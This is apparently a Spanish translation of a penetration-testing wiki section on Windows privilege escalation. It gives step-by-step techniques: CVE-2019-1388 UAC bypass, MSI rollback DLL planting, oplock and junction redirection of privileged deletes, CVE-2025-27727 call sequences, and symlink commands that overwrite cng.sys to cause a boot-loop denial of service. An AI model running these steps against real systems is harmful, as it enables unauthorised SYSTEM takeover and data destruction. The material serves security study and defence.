## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Suplantación de identidad de clientes de canalizaciones con nombre

Los segmentos de memoria compartida, denominados **canalizaciones**, permiten la comunicación y la transferencia de datos entre procesos.

Windows ofrece una función llamada **canalizaciones con nombre**, que permite a procesos no relacionados compartir datos, incluso a través de distintas redes. Esto se asemeja a una arquitectura cliente/servidor, con roles definidos como **servidor de canalización con nombre** y **cliente de canalización con nombre**.

Cuando un **cliente** envía datos a través de una canalización, el **servidor** que la configuró puede **adoptar la identidad** del **cliente**, siempre que tenga los derechos necesarios de **SeImpersonate** . Identificar un **proceso privilegiado** que se comunique mediante una canalización que puedas imitar ofrece la oportunidad de **obtener más privilegios** al adoptar la identidad de ese proceso cuando interactúe con la canalización que hayas establecido. Puedes encontrar guías útiles [**aquí**](named-pipe-client-impersonation.md) y [**aquí**](#from-high-integrity-to-system) con instrucciones para ejecutar un ataque de este tipo.

Además, la siguiente herramienta permite **interceptar la comunicación de una canalización con nombre mediante una herramienta como Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **y esta herramienta permite enumerar y ver todas las canalizaciones para encontrar vías de escalada de privilegios** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Escritura remota de DWORD en Telephony tapsrv para lograr ejecución remota de código

El servicio de telefonía (TapiSrv) en modo servidor expone `\\pipe\\tapsrv` (MS-TRP). Un cliente remoto autenticado puede abusar de la ruta de eventos asíncronos basada en mailslots para convertir `ClientAttach` en una **escritura de 4 bytes** arbitraria en cualquier archivo existente en el que pueda escribir `NETWORK SERVICE`; después, puede obtener derechos de administrador de Telephony y cargar una DLL arbitraria como servicio. Flujo completo:

- `ClientAttach` con `pszDomainUser` establecido en una ruta existente con permisos de escritura → el servicio lo abre mediante `CreateFileW(..., OPEN_EXISTING)` y lo usa para las escrituras de eventos asíncronos.
- Cada evento escribe en ese identificador el `InitContext`, controlado por el atacante, procedente de `Initialize`. Registra una aplicación de línea con `LRegisterRequestRecipient` (`Req_Func 61`), activa `TRequestMakeCall` (`Req_Func 121`), recupera los eventos mediante `GetAsyncEvents` (`Req_Func 0`) y, a continuación, anula el registro o apaga el servicio para repetir las escrituras de forma determinista.
- Añádete a `[TapiAdministrators]` en `C:\Windows\TAPI\tsec.ini`, vuelve a conectarte y luego llama a `GetUIDllName` con una ruta arbitraria a una DLL para ejecutar `TSPI_providerUIIdentify` como `NETWORK SERVICE`.

Más detalles:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Varios

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Extensiones de archivo que pueden ejecutar contenido en Windows

Visita la página **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Abuso de controladores de protocolo / ShellExecute mediante renderizadores Markdown

Los enlaces Markdown en los que se puede hacer clic y que se pasan a `ShellExecuteExW` pueden activar controladores de URI peligrosos (`file:`, `ms-appinstaller:` o cualquier esquema registrado) y ejecutar archivos controlados por un atacante como el usuario actual. Consulta:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Supervisión de líneas de comandos en busca de contraseñas**

Al obtener una shell como usuario, puede haber tareas programadas u otros procesos en ejecución que **pasen credenciales en la línea de comandos**. El script siguiente captura las líneas de comandos de los procesos cada dos segundos y compara el estado actual con el anterior; muestra las diferencias.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Robar contraseñas de los procesos

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>De usuario con privilegios bajos a NT\AUTHORITY SYSTEM (CVE-2019-1388) / omisión de UAC

Si tienes acceso a la interfaz gráfica (mediante consola o RDP) y UAC está habilitado, en algunas versiones de Microsoft Windows es posible ejecutar un terminal u otro proceso como «NT\AUTHORITY SYSTEM» desde un usuario sin privilegios.

Esto permite escalar privilegios y omitir UAC al mismo tiempo mediante la misma vulnerabilidad. Además, no es necesario instalar nada y el binario utilizado durante el proceso está firmado y publicado por Microsoft.

Algunos de los sistemas afectados son los siguientes:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Para explotar esta vulnerabilidad, es necesario seguir estos pasos:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Todos los archivos e información necesarios están en el siguiente repositorio de GitHub:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>De administrador con integridad media a nivel de integridad alto / omisión de UAC

Lee esto para **aprender sobre los niveles de integridad**:


{{#ref}}
integrity-levels.md
{{#endref}}

Después, **lee esto para aprender sobre UAC y sus métodos de omisión:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Cargar uniones de directorio en una raíz servida

Una aplicación puede crear un subdirectorio predecible para las cargas, escribir en él un nombre de archivo proporcionado por quien la invoca y luego procesar el archivo. Si un usuario con pocos privilegios puede eliminar y sustituir ese subdirectorio por una unión NTFS antes de la escritura del lado del servidor, la escritura podría seguir la unión hasta un directorio servido por la web. Un script colocado allí puede ejecutarse con la identidad del servicio web si el servidor ejecuta ese tipo de archivo. Esto constituye un límite de escritura arbitraria específico de la aplicación; que el directorio de carga permita escribir o que ya exista una unión no basta para demostrarlo.

Comprueba cómo se construye exactamente la ruta y los tiempos en el controlador de carga, los permisos efectivos del usuario para eliminar y crear el subdirectorio, las ACL efectivas del destino, si el escritor sigue los puntos de reanálisis y si el servidor web ejecuta archivos en ese destino. Confirma por separado las identidades de proceso del escritor y del servidor web. Un inventario pasivo puede mostrar las ACL de los directorios y los metadatos de reanálisis, pero no permite determinar el comportamiento del controlador ni una futura sustitución por una unión. Si la ejecución se produce con una cuenta de servicio, inspecciona el **token real del proceso** antes de considerar una vía distinta basada en privilegios del token.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Limpieza de tareas programadas privilegiadas activada por WNF

Una tarea programada que impide la ejecución manual aún puede exponer un activador accesible sin privilegios. Al auditar una tarea con privilegios, exporta su XML e inspecciona **todos** los desencadenadores, así como la DACL, el principal y la acción de la tarea. En particular, un `WnfStateChangeTrigger` indica un estado de Windows Notification Facility (WNF); si ese estado protegible permite al usuario actual publicar una actualización, el usuario puede iniciar indirectamente la tarea con la identidad configurada para ella, a pesar de `<AllowStartOnDemand>false</AllowStartOnDemand>`.<sup>[[43]](#references)</sup>

Por ejemplo, la tarea Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` se ejecutaba como SYSTEM, aceptaba actualizaciones del estado WNF `7508BCA32C079E41` de un usuario estándar y luego inspeccionaba `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` incluso cuando Recall estaba deshabilitado.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Para comprobar la accesibilidad, resuelve `ZwUpdateWnfStateData` desde `ntdll.dll`, envía una actualización vacía para el nombre de estado de ocho bytes y correlaciona el estado devuelto con los datos de la última ejecución de la tarea o con la actividad de Procmon. La siguiente prueba reducida usa la secuencia de bytes del ejemplo de la tarea Recall; sustituye los bytes por los exportados para la tarea que se está probando.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Convertir la limpieza recursiva en eliminación con privilegios

La primitiva útil no es solo el desencadenador, sino una rutina de limpieza con privilegios que acepta un directorio controlado por un atacante. Sigue la operación desde la enumeración hasta la mutación final: detección de perfiles o sesiones, elementos secundarios seleccionados mediante comodines, `SHCreateItemFromParsingName` e `IFileOperation::DeleteItem` son indicios sólidos de que una ruta previamente comprobada se recorrerá después de forma recursiva. Si los elementos descendientes no se abren en relación con identificadores de directorio de confianza ni se validan antes de eliminarlos, un atacante puede cambiar la resolución entre la enumeración y el uso.<sup>[[43]](#references)</sup>

Combina el desencadenador WNF con la [sustitución mediante oplock, punto de unión y enlace simbólico del Administrador de objetos](#from-folder-contents-delete-to-system-eop) que se describe a continuación: el oplock pausa el limpiador después de que selecciona el elemento secundario legítimo, mientras se sustituye el directorio antecesor modificable, de modo que la eliminación con privilegios, al reanudarse, resuelve la ruta a través de `\RPC Control` hasta el destino protegido. En la cadena de Recall, esto permitió que SYSTEM eliminara `C:\Config.Msi`, como exigía la técnica de reversión de MSI documentada.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Los elementos descendientes anidados eluden las correcciones superficiales de puntos de análisis

Validar únicamente la raíz controlada por el atacante y su elemento secundario inmediato no protege una eliminación recursiva basada en rutas. Mantén legítimos esos objetos comprobados y traslada la sustitución mediante punto de unión/oplock a un elemento secundario adicional por debajo de ellos; `IFileOperation::DeleteItem` acabará llegando al descendiente no validado y seguirá su nuevo destino. CVE-2026-20941 surgió exactamente de esta clase de corrección incompleta: tras el primer parche de Recall, se validaban `UKP` y el directorio con forma de GUID, pero se conservaba la antigua operación de eliminación recursiva.<sup>[[43]](#references)</sup>

El patrón seguro consiste en abrir **cada elemento descendiente** en relación con un identificador de directorio que ya sea de confianza, obtener y verificar la ruta/el objeto resuelto final y aplicar la disposición de eliminación a ese identificador verificado. No valides un prefijo para luego volver a una eliminación recursiva basada en rutas. Durante la revisión del parche, inspecciona también las estructuras en el punto real de llamada: en este caso, la inspección en tiempo de ejecución de `OBJECT_ATTRIBUTES` en `NtCreateFile` mostró un `RootDirectory` no nulo y un nombre relativo `{GUID}\\secure_file.lock`, lo que refutaba el engañoso resultado del descompilador que sugería una segunda primitiva `FILE_DELETE_ON_CLOSE`.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>De la eliminación, el traslado o el cambio de nombre arbitrarios de carpetas a la elevación de privilegios a SYSTEM

La técnica descrita [**en esta publicación del blog**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) con un código de explotación [**disponible aquí**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

El ataque consiste básicamente en abusar de la función de reversión de Windows Installer para reemplazar archivos legítimos por archivos maliciosos durante el proceso de desinstalación. Para ello, el atacante debe crear un **instalador MSI malicioso** que se utilizará para secuestrar la carpeta `C:\Config.Msi`, que Windows Installer utilizará más adelante para almacenar archivos de reversión durante la desinstalación de otros paquetes MSI, cuyos archivos de reversión se habrán modificado para incluir la carga maliciosa.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Inyección de ruta de limpieza COM de Windows Installer (CVE-2025-27727)

Un cliente con privilegios bajos puede acceder al servicio `msiexec.exe` de SYSTEM mediante el objeto COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). La ingeniería inversa identificó las llamadas pertinentes de `IMsiServer`: `MsiBeginTransactionW` en el desplazamiento de la vtable `0xA0`, `SetEEUIDirectoryAndFilter` en `0xC8` y `CleanupTempPackages` en `0x50`. Estos nombres y desplazamientos se determinaron mediante ingeniería inversa y pueden variar entre compilaciones.<sup>[[41]](#references)</sup>

Para un usuario no administrador, `SetEEUIDirectoryAndFilter` suplanta al autor de la llamada solo mientras abre la ruta proporcionada con `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` y `FILE_FLAG_OPEN_REPARSE_POINT`. Esto demuestra que quien realiza la llamada puede eliminar el directorio y evita seguir un punto de reanálisis, pero **no** vincula el objeto de archivo comprobado con la limpieza posterior ni demuestra que Windows Installer lo haya creado.<sup>[[41]](#references)</sup>

Después de `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` programa la ruta como carpeta, independientemente del argumento de filtro de quien realiza la llamada. El servicio escribe un valor `REG_DWORD` con nombre bajo `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: el nombre del valor es la ruta controlada por quien realiza la llamada y los datos `0x00000002` indican el atributo de carpeta. A continuación, `CleanupTempPackages(NULL, FALSE)` inicia directamente la limpieza. Su proceso de trabajo con privilegios elevados enumera los valores del registro y pasa las entradas de carpeta a `FDeleteFolder` para eliminarlas recursivamente, sin comprobar el origen de las rutas. Si la eliminación normal falla, el código también llama a `LockdownPath`, borra los atributos del archivo y vuelve a intentarlo.<sup>[[41]](#references)</sup>

La secuencia mínima de llamadas recuperada de `msi.dll` es:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

La primitiva útil consiste en reutilizar la ruta, no en redirigir mediante una unión. Registra un `C:\Config.Msi` creado por el atacante, elimínalo y deja que Windows Installer vuelva a crear posteriormente la misma ruta de acceso con datos de reversión protegidos. La limpieza confía en el nombre obsoleto `TempPackages` y elimina el nuevo directorio como SYSTEM. Esto elude el límite previsto por `FILE_FLAG_OPEN_REPARSE_POINT` y la mitigación de confianza en la redirección, ya que no se necesita ningún punto de reanálisis.<sup>[[41]](#references)</sup>

Esta primitiva de eliminación encaja en la cadena de reversión que se describe a continuación: conserva el registro independiente `Installer\Folders`, elimina el `C:\Config.Msi` protegido, vuelve a crearlo con una DACL NULL y conserva un identificador con permiso `WRITE_DAC` antes de que el instalador endurezca la DACL. El identificador abierto previamente puede restaurar una DACL permisiva mediante `NtSetSecurityObject`, tras lo cual se puede reemplazar el archivo `.rbs` generado antes de que se reanude la reversión.<sup>[[41]](#references)</sup>

Microsoft corrigió la ruta impidiendo que `CMsiTransaction::SetEEUIDirectoryAndFilter` llame a `ScheduleFileOrFolderDelete` cuando está habilitada la nueva opción de funcionalidad. La llamada COM aún puede devolver un resultado satisfactorio, pero ya no añade la ruta controlada por el atacante a `TempPackages`. Instala las actualizaciones de seguridad de Windows de abril de 2025 en lugar de usar el retorno satisfactorio del método como prueba de que se aplicó el parche.<sup>[[41]](#references)[[42]](#references)</sup>

La técnica resumida es la siguiente:

1. **Etapa 1 – Preparación del secuestro (dejar `C:\Config.Msi` vacío)**

- Paso 1: Instalar el MSI
    - Crear un `.msi` que instale un archivo inofensivo (p. ej., `dummy.txt`) en una carpeta con permisos de escritura (`TARGETDIR`).
    - Marcar el instalador como **«compatible con UAC»**, para que un **usuario no administrador** pueda ejecutarlo.
    - Mantener abierto un **identificador** del archivo después de la instalación.

- Paso 2: Iniciar la desinstalación
    - Desinstalar el mismo `.msi`.
    - El proceso de desinstalación empieza a mover archivos a `C:\Config.Msi` y a cambiarles el nombre por archivos `.rbf` (copias de seguridad de reversión).
    - **Consultar el identificador del archivo abierto** con `GetFinalPathNameByHandle` para detectar cuándo el archivo pasa a ser `C:\Config.Msi\<random>.rbf`.

- Paso 3: Sincronización personalizada
    - El `.msi` incluye una **acción de desinstalación personalizada (`SyncOnRbfWritten`)** que:
        - Indica cuándo se ha escrito `.rbf`.
        - Luego **espera** a otro evento antes de continuar con la desinstalación.

- Paso 4: Impedir la eliminación de `.rbf`
    - Cuando se reciba la señal, **abrir el archivo `.rbf`** sin `FILE_SHARE_DELETE`; así se **impide que se elimine**.
    - Luego **enviar una señal de vuelta** para que la desinstalación pueda terminar.
    - Windows Installer no puede eliminar `.rbf` y, como no puede eliminar todo el contenido, **no se elimina `C:\Config.Msi`**.

- Paso 5: Eliminar manualmente `.rbf`
    - Tú (el atacante) eliminas manualmente el archivo `.rbf`.
    - Ahora **`C:\Config.Msi` está vacío**, listo para ser secuestrado.

> En este punto, **activar la vulnerabilidad de eliminación arbitraria de carpetas con privilegios de SYSTEM** para eliminar `C:\Config.Msi`.

2. **Etapa 2 – Sustitución de los scripts de reversión por scripts maliciosos**

- Paso 6: Volver a crear `C:\Config.Msi` con ACL débiles
    - Volver a crear tú mismo la carpeta `C:\Config.Msi`.
    - Establece **ACL débiles** (p. ej., Everyone:F) y **mantén un identificador abierto** con `WRITE_DAC`.

- Paso 7: Ejecuta otra instalación
    - Instala de nuevo el `.msi` con:
        - `TARGETDIR`: ubicación con permisos de escritura.
        - `ERROROUT`: una variable que provoca un error forzado.
    - Esta instalación se usará para activar de nuevo la **reversión** , que lee `.rbs` y `.rbf`.

- Paso 8: Supervisa `.rbs`
    - Usa `ReadDirectoryChangesW` para supervisar `C:\Config.Msi` hasta que aparezca un nuevo `.rbs`.
    - Captura su nombre de archivo.

- Paso 9: Sincroniza antes de la reversión
    - El `.msi` contiene una **acción de instalación personalizada (`SyncBeforeRollback`)** que:
        - Señala un evento cuando se crea el `.rbs`.
        - Luego **espera** antes de continuar.

- Paso 10: Vuelve a aplicar una ACL débil
    - Después de recibir el evento `.rbs created`:
        - Windows Installer **vuelve a aplicar ACL sólidas** a `C:\Config.Msi`.
        - Pero, como todavía tienes un identificador con `WRITE_DAC`, puedes **volver a aplicar ACL débiles** .

> Las ACL **solo se aplican al abrir un identificador**, así que todavía puedes escribir en la carpeta.

- Paso 11: Coloca archivos `.rbs` y `.rbf` falsos
    - Sobrescribe el archivo `.rbs` con un **script de reversión falso** que indique a Windows que:
        - Restaure tu archivo `.rbf` (DLL maliciosa) en una **ubicación privilegiada** (p. ej., `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Coloca tu archivo `.rbf` falso, que contiene una **DLL de carga maliciosa a nivel de SYSTEM**.

- Paso 12: Activa la reversión
    - Señala el evento de sincronización para que el instalador reanude la ejecución.
    - Una **acción personalizada de tipo 19 (`ErrorOut`)** está configurada para **hacer que la instalación falle intencionadamente** en un punto determinado.
    - Esto hace que **comience la reversión**.

- Paso 13: SYSTEM instala tu DLL
    - Instalador de Windows:
        - Lee tu archivo `.rbs` malicioso.
        - Copia tu DLL `.rbf` en la ubicación de destino.
    - Ahora tienes tu **DLL maliciosa en una ruta cargada por SYSTEM**.

- Paso final: ejecutar código como SYSTEM
    - Ejecuta un **binario de elevación automática de confianza** (p. ej., `osk.exe`) que cargue la DLL cuyo acceso has secuestrado.
    - **¡Boom!**: Tu código se ejecuta **como SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>De eliminar, mover o cambiar el nombre de archivos arbitrarios a una EoP de SYSTEM

La técnica principal de reversión de MSI (la anterior) presupone que puedes eliminar una **carpeta completa** (p. ej., `C:\Config.Msi`). Pero ¿qué pasa si tu vulnerabilidad solo permite **eliminar archivos arbitrarios** ?

Podrías aprovechar las **internas de NTFS**: cada carpeta tiene un flujo de datos alternativo oculto llamado:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Este flujo almacena los **metadatos del índice** de la carpeta.

Así que, si **eliminas el flujo `::$INDEX_ALLOCATION`** de una carpeta, NTFS **elimina la carpeta completa** del sistema de archivos.

Puedes hacerlo con API estándar de eliminación de archivos, como:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Aunque estés llamando a una API para eliminar un *archivo* , esta **elimina la carpeta en sí**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>De eliminar el contenido de una carpeta a una EoP de SYSTEM
¿Qué pasa si tu primitiva no te permite eliminar archivos o carpetas arbitrarios, pero **sí permite eliminar el contenido de una carpeta controlada por un atacante**?

1. Paso 1: preparar una carpeta y un archivo señuelo
- Crea: `C:\temp\folder1`
- Dentro: `C:\temp\folder1\file1.txt`

2. Paso 2: colocar un **oplock** en `file1.txt`
- El oplock **pausa la ejecución** cuando un proceso con privilegios intenta eliminar `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Paso 3: Activar el proceso SYSTEM (p. ej., `SilentCleanup`)
- Este proceso examina carpetas (p. ej., `%TEMP%`) e intenta eliminar su contenido.
- Cuando llega a `file1.txt`, se **activa el oplock** y transfiere el control a la devolución de llamada.

4. Paso 4: Dentro de la devolución de llamada del oplock: redirigir la eliminación

- Opción A: Mover `file1.txt` a otra ubicación
    - Esto vacía `folder1` sin romper el oplock.
    - No elimines `file1.txt` directamente: eso liberaría el oplock antes de tiempo.

- Opción B: Convertir `folder1` en un **punto de unión**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Opción C: Crear un **enlace simbólico** en `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Esto apunta al flujo interno de NTFS que almacena los metadatos de la carpeta; al eliminarlo, se elimina la carpeta.

5. Paso 5: Liberar el oplock
- El proceso SYSTEM continúa e intenta eliminar `file1.txt`.
- Pero ahora, debido al punto de unión y al enlace simbólico, en realidad está eliminando:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Resultado**: SYSTEM elimina `C:\Config.Msi`.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>De la creación de carpetas arbitrarias a una denegación de servicio permanente

Aprovecha una primitiva que te permite **crear cualquier carpeta como SYSTEM/administrador** , incluso si **no puedes escribir archivos** o **establecer permisos débiles**.

Crea una **carpeta** (no un archivo) con el nombre de un **controlador crítico de Windows**, por ejemplo:
```
C:\Windows\System32\cng.sys
```

- Esta ruta normalmente corresponde al controlador en modo kernel `cng.sys`.
- Si **la creas de antemano como carpeta**, Windows no podrá cargar el controlador real durante el arranque.
- Luego, Windows intenta cargar `cng.sys` durante el arranque.
- Ve la carpeta, **no puede resolver el controlador real** y **se bloquea o detiene el arranque**.
- No hay **ningún mecanismo alternativo** ni **recuperación** sin intervención externa (p. ej., reparación del arranque o acceso al disco).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>De rutas privilegiadas de registro y copia de seguridad, y enlaces simbólicos de OM, a la sobrescritura arbitraria de archivos o la denegación de servicio durante el arranque

Cuando un **servicio con privilegios** escribe registros o exportaciones en una ruta leída de una **configuración modificable**, redirige esa ruta mediante **enlaces simbólicos del Administrador de objetos + puntos de montaje NTFS** para convertir la escritura privilegiada en una sobrescritura arbitraria (incluso **sin** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Requisitos**
- El archivo de configuración que almacena la ruta de destino puede ser escrito por el atacante (p. ej., `%ProgramData%\...\.ini`).
- Capacidad para crear un punto de montaje en `\RPC Control` y un enlace simbólico a un archivo OM (las [herramientas de prueba de enlaces simbólicos](https://github.com/googleprojectzero/symboliclink-testing-tools) de James Forshaw).<sup>[[16]](#references)[[17]](#references)</sup>
- Una operación privilegiada que escriba en esa ruta (registro, exportación, informe).

**Cadena de ejemplo**
1. Lee la configuración para recuperar el destino del registro privilegiado, p. ej., `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` en `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Redirige la ruta sin privilegios de administrador:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Espera a que el componente privilegiado escriba el registro (p. ej., un administrador activa «enviar SMS de prueba»). La escritura se realizará ahora en `C:\Windows\System32\cng.sys`.
4. Inspecciona el destino sobrescrito (con un analizador hexadecimal/PE) para confirmar la corrupción; al reiniciar, Windows se verá obligado a cargar la ruta del controlador manipulada → **ciclo de reinicios que provoca una denegación de servicio**. Esto también se puede aplicar a cualquier archivo protegido que un servicio privilegiado vaya a abrir para escritura.

> Normalmente, `cng.sys` se carga desde `C:\Windows\System32\drivers\cng.sys`, pero, si existe una copia en `C:\Windows\System32\cng.sys`, se puede intentar cargarla primero, lo que la convierte en un destino fiable para provocar una denegación de servicio con datos corruptos.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**De integridad alta a SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Nuevo servicio**

Si ya estás ejecutando un proceso con integridad alta, la **ruta a SYSTEM** puede ser sencilla: basta con **crear y ejecutar un servicio nuevo**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Al crear el binario del servicio, asegúrate de que sea un servicio válido o de que el binario realice rápidamente las acciones necesarias, ya que se cerrará en 20 s si no es un servicio válido.

### AlwaysInstallElevated

Desde un proceso con integridad alta, puedes intentar **habilitar las entradas del registro AlwaysInstallElevated** e **instalar** una shell inversa mediante un contenedor _**.msi**_ .\
[Aquí encontrarás más información sobre las claves del registro implicadas y cómo instalar un paquete _.msi_ .](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>De integridad alta + privilegio SeImpersonate a System

**Puedes** [**encontrar el código aquí**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>De SeDebug + SeImpersonate a privilegios de token completos

Si tienes esos privilegios de token (probablemente los encuentres en un proceso que ya tenga integridad alta), podrás **abrir casi cualquier proceso** (excepto los procesos protegidos) con el privilegio SeDebug, **copiar el token** del proceso y crear un **proceso arbitrario con ese token**.\
Con esta técnica, normalmente se **selecciona cualquier proceso que se ejecute como SYSTEM con todos los privilegios del token** (_sí, puedes encontrar procesos SYSTEM que no tengan todos los privilegios del token_).\
**Puedes encontrar un** [**ejemplo de código que ejecuta la técnica propuesta aquí**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Tuberías con nombre**

Meterpreter utiliza esta técnica para escalar privilegios en `getsystem`. La técnica consiste en **crear una tubería y luego crear o abusar de un servicio para que escriba en ella**. Entonces, el **servidor** que creó la tubería usando el privilegio **`SeImpersonate`** podrá **suplantar el token** del cliente de la tubería (el servicio), obteniendo privilegios de SYSTEM.\
Si quieres [**obtener más información sobre las tuberías con nombre, lee esto**](#named-pipe-client-impersonation).\
Si quieres leer un ejemplo de [**cómo pasar de integridad alta a System usando tuberías con nombre, lee esto**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Secuestro de DLL

Si consigues **secuestrar una DLL** que esté **siendo cargada** por un **proceso** que se ejecuta como **SYSTEM** , podrás ejecutar código arbitrario con esos permisos. Por lo tanto, el secuestro de DLL también resulta útil para este tipo de escalada de privilegios y, además, es **mucho más fácil de conseguir desde un proceso con integridad alta** , ya que tendrá **permisos de escritura** en las carpetas que se usan para cargar DLL.\
**Puedes** [**obtener más información sobre el secuestro de DLL aquí**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**De Administrador o Servicio de red a System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

